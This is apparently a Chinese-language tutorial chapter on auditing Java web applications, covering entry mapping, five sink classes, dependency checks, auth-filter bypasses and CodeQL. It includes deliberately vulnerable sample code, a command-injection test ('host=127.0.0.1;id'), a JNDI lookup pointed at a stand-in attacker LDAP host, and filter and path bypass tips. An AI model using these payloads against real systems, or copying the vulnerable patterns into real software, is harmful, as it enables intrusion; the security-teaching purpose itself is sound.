Java 审计
========================================

本节导学
----------------------------------------
- 学完能做到：从 war 包或 Spring Boot jar 反推出全部入口，把请求参数追到命令执行、JNDI、反序列化、模板、SQL 五类 sink 上，并用依赖版本判断组件漏洞是否可达。
- 前置知识：Servlet 生命周期与过滤器（见 language/java/basic）、Spring 注解与依赖注入（见 language/framework/spring）、JNDI 与反序列化（见 language/java/jndi、language/java/unserialize）。
- 真实工作中的位置：Java 是金融、政企、大型电商的主力栈，组件化程度高，一个公共依赖出问题会波及几十套系统。Java 审计的价值往往不在找新漏洞，而在确认"这个已知漏洞在我们这套里能不能被打到"。

原理
----------------------------------------
Java Web 的请求路径比 PHP 长：容器 → Filter 链 → Servlet 或 DispatcherServlet → 拦截器 → Controller → Service → DAO。这条链上每一环都能改数据，也每一环都可能漏掉校验。

类比：像一栋有多道门禁的写字楼。大堂保安（Filter）查证件，前台（Interceptor）登记，部门经理（Controller）才决定给不给你看资料。审计要问的是：哪道门没人守、哪道门的检查能被绕（比如走货梯 ``;/``）、以及最终交资料的人会不会照着纸条上的地址去取东西。

因果链：
1. 强类型降低了注入概率，但字符串拼接、反射、反序列化、表达式求值四个能力把这条路重新打开。
2. 业务代码普遍不做类型校验，直接把 ``String`` 传给危险 API。
3. 组件生态庞大，一个版本落后的 ``fastjson`` 或 ``log4j`` 就能让整个应用失守。
4. 于是读代码的重点变成：找入口映射、找五类 sink、核对组件版本、检查鉴权链。

分类与判断
----------------------------------------
按入口分：
- Servlet：``web.xml`` 的 ``<url-pattern>`` 或注解 ``@WebServlet``。判据是 ``doGet``/``doPost`` 里的 ``getParameter``。
- Spring MVC：``@RequestMapping`` 一族。判据是方法参数上的 ``@RequestParam``、``@PathVariable``、``@RequestBody``。
- 非 HTTP 入口：消息队列消费者、定时任务、RMI、WebService、``/actuator`` 管理端点。判据是这些入口通常没有鉴权，且带反序列化。

按危险能力分（五类 sink）：命令执行（``Runtime.exec``、``ProcessBuilder``）、JNDI（``InitialContext.lookup``）、反序列化（``readObject``、``JSON.parse``）、模板与表达式（SpEL、OGNL、Thymeleaf、Freemarker）、SQL（``Statement`` 拼接、MyBatis 的 ``${}``）。判据是参数能否被外部影响。

按鉴权覆盖分：全局覆盖（Spring Security 统一拦截）、注解覆盖（``@PreAuthorize``）、无覆盖（接口裸奔）。判据是删掉 Cookie 后是否仍返回 200。

前置知识速查
----------------------------------------
1. 参数绑定：``@RequestParam("name")`` 对应 ``?name=``，``@PathVariable`` 对应路径段，``@RequestBody`` 对应整个请求体。
2. Filter 在 Servlet 之前、能包装 request；Interceptor 在 DispatcherServlet 之后、拿得到 HandlerMethod。判据是注解与包装能否被绕过。
3. MyBatis 的 ``#{}`` 走预编译占位符，``${}`` 是字符串替换。判据是有没有引号包裹。
4. JDK 版本决定 JNDI 能否远程加载：8u191 之后 ``trustURLCodebase`` 默认关闭，需要本地 Gadget；类路径上有 Commons-Collections、Spring、Groovy 就有可用链，``ysoserial`` 可按链生成载荷。

环境准备
----------------------------------------
起一个带漏洞的 Java 靶场，并把待审计项目的依赖与产物摊开：

::

    cd vulhub/fastjson/1.2.24-rce && docker compose up -d     # 访问 http://TARGET:PORT/
    mvn clean package -DskipTests && mvn dependency:tree > tree.txt

分步实操
----------------------------------------
Step 1：反推入口并认出 source
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：源码可能拿不到，jar 与 war 一定拿得到；先确定有多少个门，再看参数从哪一行进来。

::

    unzip -p app.war WEB-INF/web.xml | grep -A2 "url-pattern"
    jar tf app.jar | grep -E "Controller|Servlet|Filter" | head -n 30

应看到：``<servlet-mapping>`` 清单，或一批以 ``Controller`` 结尾的类名。
判读：有 ``web.xml`` 说明是传统 Servlet 或老 Spring MVC；只有 ``BOOT-INF/classes`` 说明是 Spring Boot，入口在 ``@RequestMapping`` 上。actuator 是否存在，直接决定有没有"免登录读配置"的可能。下面两类代码是最常见的形态：

::

    @WebServlet("/download")
    public class DownloadServlet extends HttpServlet {
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            String name = req.getParameter("name");                             // source
            File f = new File(getServletContext().getRealPath("/up"), name);    // 无 basename
            resp.getWriter().write(new String(Files.readAllBytes(f.toPath()))); // sink：任意文件读
        }
    }
    @RestController
    @RequestMapping("/api")
    public class ApiController {
        @GetMapping("/ping")
        public String ping(@RequestParam String host) throws Exception {
            return run("ping -c 1 " + host);                                    // sink：命令执行
        }
        @PostMapping("/parse")
        public Object parse(@RequestBody String body) {
            return JSON.parse(body);                                            // sink：反序列化
        }
    }

应看到：``getParameter`` 与 ``@RequestParam`` 是 source，``new File``、``run``、``JSON.parse`` 是 sink，中间没有白名单。
判读：Spring 侧要看类上的 ``@RequestMapping`` 前缀拼出完整 URL 才能发请求；参数名拿不到时，用报错信息或 Swagger 文档补。

Step 2：命令执行与 JNDI
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：命令执行要区分"拼接成一个字符串"与"传数组"；JNDI 要看 ``lookup`` 入参是否可控、JDK 是否允许远程加载。

::

    grep -rnE "Runtime\.getRuntime\(\)\.exec|new ProcessBuilder" --include=*.java .
    grep -rnE "\.lookup\s*\(|InitialContext|InitialDirContext" --include=*.java .
    curl "http://TARGET:PORT/api/ping?host=127.0.0.1;id"                   # 命令执行验证
    curl "http://TARGET:PORT/api/lookup?url=ldap://ATTACKER_HOST:PORT/a"   # JNDI 验证

应看到：``exec(String)`` 且参数含 ``+`` 拼接的是候选；验证时响应出现 ``uid=`` 行，或 LDAP 侧收到连接与查询。
判读：命令注入里 ``;`` 被过滤就换 ``|``、``$()``、``%0a``。JNDI 只收到连接而没执行代码，通常是 JDK 高版本或类路径缺 Gadget，此时结论写成"可探测"或"可 SSRF"，不要夸大成 RCE。

Step 3：反序列化与模板表达式
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：反序列化找入口找链，模板注入要区分"模板名可控"与"模板内容可控"。

::

    grep -rnE "ObjectInputStream|readObject\(\)|XMLDecoder" --include=*.java .
    grep -rn "JSON.parse\|enableAutoType\|autoTypeSupport" --include=*.java .
    grep -rnE "SpelExpressionParser|parseExpression|Ognl\.getValue|process\(" --include=*.java .

应看到：显式入口（Session、缓存、RPC）与隐式入口（fastjson 的 ``@type``）；``parseExpression(userInput)`` 是最直接的表达式可控点。
判读：fastjson 1.2.24 及更早默认开 AutoType，1.2.25 到 1.2.47 有多轮绕过。验证用 ``@type`` 指向已知 Gadget，只观察 DNS 或 HTTP 回连，不要上破坏性 payload。SpEL 的最小验证是 ``#{7*7}`` 变成 ``49``，再升级到 ``T(java.lang.Runtime)``。

Step 4：SQL 与文件操作
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：Java 的 SQL 注入主要来自拼接与 ``${}``；文件问题来自路径拼接与解压。

::

    grep -rnE "createStatement\(\)|new File\(|Paths\.get\(|ZipEntry|getOriginalFilename" --include=*.java .
    grep -rn '\${' --include=*.xml . | grep -v "#{"

应看到：``"select * from t where id = " + id`` 与 Mapper 里的 ``${orderBy}`` 是典型命中；``ZipEntry.getName()`` 直接拼路径会导致解压穿越。
判读：``${}`` 只在无法用 ``#{}`` 的位置出现（表名、排序字段），这些位置必须白名单。验证用 ``?sort=id,(select 1)`` 或时间盲注看响应延迟；能绕过 ``..`` 过滤说明必须比较规范化后的路径。

Step 5：依赖组件版本对照
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：Java 审计里性价比最高的一步。

::

    mvn dependency:tree -Dincludes=com.alibaba:fastjson
    mvn -q dependency:list | grep -iE "fastjson|shiro|log4j|xstream|struts|spring-core"
    unzip -l app.jar | grep -iE "fastjson|log4j|shiro"      # 产物里的版本才是运行时版本

应看到：传递依赖里出现的老版本，往往比 ``pom.xml`` 里写的主版本更老。
判读：版本命中只说明"可能有洞"，还要判断三个条件——入口是否可达（有没有用到该组件的解析功能）、是否需要认证、是否被 WAF 挡住。三条都满足才写成高危。

Step 6：过滤器链与鉴权遗漏
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：Java 的越权大多不是"没写鉴权"，而是"写了但没盖住"。

::

    grep -rn "permitAll\|antMatchers\|requestMatchers\|addPathPatterns\|excludePathPatterns" --include=*.java .
    grep -rn "@PreAuthorize\|@Secured\|@RolesAllowed" --include=*.java .

应看到：白名单路径列表、拦截器注册与排除列表、注解清单三份东西。
判读：核对四件事——白名单里有没有 ``/api/**`` 这种过大范围；``Filter`` 的 ``urlPatterns`` 是否只写了 ``/*.do`` 而漏掉 ``/api/*``；路径绕过是否可用（``/api/admin/``、``/api/admin;/``、``/API/ADMIN``、URL 编码）；``@PreAuthorize`` 在同类内部调用时不生效，这是漏权的高频原因。

验证与判读
----------------------------------------
成功的证据链：能读到预期文件（路径穿越）→ 或响应出现命令输出（exec）→ 或攻击机收到回连（JNDI/反序列化）→ 或返回了不该返回的数据（越权）。
失败时先查三件事：URL 是否真的映射到这个方法（看启动日志的 mapping 表）、参数是否被全局 Filter 拦掉、组件版本是否已经修掉（比对补丁 commit）。

审计清单
----------------------------------------
- 入口与输入清单：``web.xml`` 映射、路由注解、消息消费者、定时任务、actuator 端点；以及 ``@RequestParam``、``@PathVariable``、``@RequestBody``、Header、Cookie、上传文件、反序列化流。
- Sink 清单：exec、lookup、readObject/JSON.parse、模板与表达式、SQL、文件与 Zip。
- 鉴权清单：过滤器链顺序、白名单范围、注解覆盖、资源归属判断（IDOR）。
- 依赖与配置清单：SCA 结果与 CVE 对照并标注可达性；actuator 暴露范围、调试开关、默认口令。

CodeQL 思路
----------------------------------------
- 流程：建库 → 跑官方安全套件建立基线 → 用自定义查询补业务框架特有点。自定义规则以 ``RemoteFlowSource`` 为源、以 exec / lookup / readObject 为汇聚点，中间用 ``isSanitized`` 排除有效过滤。
- 结果要人工复看：框架的 taint step 常断在接口与实现之间导致漏报，DTO 与 Entity 的字段赋值又常造成误报。

::

    codeql database create db --language=java --command="mvn clean package -DskipTests"
    codeql database analyze db java-security-extended.qls --format=sarifv2.1 --output=result.sarif
    codeql query run --database=db path/to/custom.ql

常见坑
----------------------------------------
- 只看 ``pom.xml`` 不看 ``BOOT-INF/lib``：打包产物里的版本才是运行时版本。
- 看到 ``PreparedStatement`` 就认为无注入：``ORDER BY``、表名、``LIKE`` 拼接处仍然要拼。
- 把 actuator 暴露当成普通信息泄露：``heapdump`` 能直接捞出内存里的口令与密钥。
- 忽略 RMI 与消息队列入口：它们没有 HTTP 鉴权，反序列化风险却最高。
- 用 ``contains("..")`` 判断路径穿越：``..;/``、编码、多重解码都能绕。

练习
----------------------------------------
1. 在 vulhub 的 fastjson 环境用一条 ``@type`` 载荷触发 DNS 回连，说明为什么不需要 RCE 就能证明漏洞存在。
2. 给 ``DownloadServlet`` 加上 ``getCanonicalPath`` 前缀校验，判断它能否挡住 ``../`` 与编码后的穿越。
3. 找一个 Shiro 环境，判断 ``rememberMe`` 反序列化用的是哪条 Gadget 链，依据是什么。
4. 用 CodeQL 写一条查询：找出 ``@RequestParam`` 直接流入 ``exec`` 的路径，并统计误报来源；再给一个 Spring 项目配 ``permitAll`` 白名单，写出三种能绕过路径匹配的请求并给出修法。

小结
----------------------------------------
原理是"强类型挡不住字符串拼接与反射"，判据是"入口可达 + sink 可控 + 版本未修 + 鉴权未覆盖"，动作是"反推入口 → 标注五类 sink → 版本对照 → 查过滤器链"。

参考链接
----------------------------------------
- `OWASP Top 10 <https://owasp.org/www-project-top-ten/>`_
- `OWASP Dependency-Check <https://owasp.org/www-project-dependency-check/>`_
- `CodeQL Documentation <https://codeql.github.com/docs/>`_
- `Vulhub <https://github.com/vulhub/vulhub>`_
